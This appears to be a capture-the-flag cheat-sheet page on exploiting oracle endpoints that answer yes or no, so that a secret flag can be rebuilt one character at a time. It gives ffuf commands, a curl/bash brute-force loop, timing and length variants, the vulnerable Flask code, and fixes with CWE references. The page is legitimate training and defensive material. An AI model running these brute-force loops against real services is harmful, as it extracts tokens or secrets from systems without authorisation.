# Oracles (reconstruct a secret one character at a time)

**Signs**: an endpoint answers a guess with only yes/no — status 200 vs 403/404, "valid"/"invalid",
true/false, a count, a visible row, or a slower response. Hint "it only says yes", "one letter,
then another".

## Find the oracle
- Endpoint names: `/oracle`, `/check`, `/verify`, `/validate`, `/exists`, `/startswith`, `/compare`
- Params: `prefix=`, `guess=`, `q=`, `code=`, `token=`
- Test: `?prefix=f` → yes, `?prefix=x` → no. Then `?prefix=fl`, `?prefix=fla`, …

## Exploit (generic script)
```bash
python scripts/leak/prefix_oracle.py "$T/oracle?prefix={}" --start 'flag{' \
       --true-status 200
python scripts/leak/prefix_oracle.py "$T/check?guess={}" --true-text 'correct'
python scripts/leak/prefix_oracle.py "$T/check" --post 'code={}' --true-text 'Yes' --charset hex
```
Options: `--true-status`, `--true-text`, `--false-text`, `--charset` (`flag` default =
`a-z0-9{}_`, `hex`, `printable`), `--start`, `--stop '}'`, `-c COOKIE`.

## Exploit with standard tools
**ffuf, one character per round**: the hit is the next char; add it to the URL and run again.
```bash
printf '%s\n' {a..z} {0..9} _ '}' > cs.txt                     # the charset
ffuf -u "$T/oracle?prefix=flag{FUZZ" -w cs.txt -mc 200          # yes = 200
ffuf -u "$T/check?guess=flag{aFUZZ" -w cs.txt -mr 'correct'     # yes = text on the page
ffuf -u "$T/check" -d 'code=flag{FUZZ' -H 'Content-Type: application/x-www-form-urlencoded' -w cs.txt -mr 'Yes'
```
Yes = a **length**? Run once with `-mc all`, see the "no" size, then `-fs <that size>`.

**curl + bash loop**, all rounds at once (`-g` stops curl from reading `{` `}` as globs):
```bash
s='flag{'; while [[ $s != *'}' ]]; do for c in {a..z} {0..9} _ '}'; do
  [ "$(curl -sg -o /dev/null -w '%{http_code}' "$T/oracle?prefix=$s$c")" = 200 ] && { s=$s$c; echo "$s"; break; }
done; done
```
Text oracle: replace the test with `curl -sg "$T/check?guess=$s$c" | grep -q correct`.
**Burp Intruder** works too (one attack per round, payload = the charset, sort by status/length).

## Variants
| Oracle type | Use |
|---|---|
| status/text | prefix_oracle.py |
| response **length** | `--true-len N` / compare with `--false-len` |
| timing (`strcmp` char-by-char, `sleep`) | measure per char; median of several requests |
| SQL boolean/time | [06-sqli/boolean-blind](../06-sqli/boolean-blind.md), [time-blind](../06-sqli/time-blind.md) |

Seen in: `leak7` (`/oracle?prefix=` → 200 when the flag starts with the prefix; charset `[a-z0-9{}_]`).

## Why it happens
The app compares your input against a secret and **tells you the result** (yes/no, 200/403, a
different message or timing). One bit per request is enough: with a prefix check you guess the
secret one character at a time (N × charset requests instead of charset^N).
```python
@app.get("/oracle")
def oracle():
    return ("yes", 200) if FLAG.startswith(request.args.get("prefix", "")) else ("forbidden", 403)
```

## Fix
- Don't expose comparisons against secrets; if you must verify, compare the **whole** value with
  `hmac.compare_digest` (constant time) and return a generic answer.
- Rate limit / lock out repeated attempts.

**Explain it (exam)**: "Observable discrepancy / information exposure (CWE-203/200): the endpoint
reveals whether the flag starts with the given prefix, so it can be brute-forced character by
character. Fix: no partial comparisons, constant-time full comparison, rate limiting."
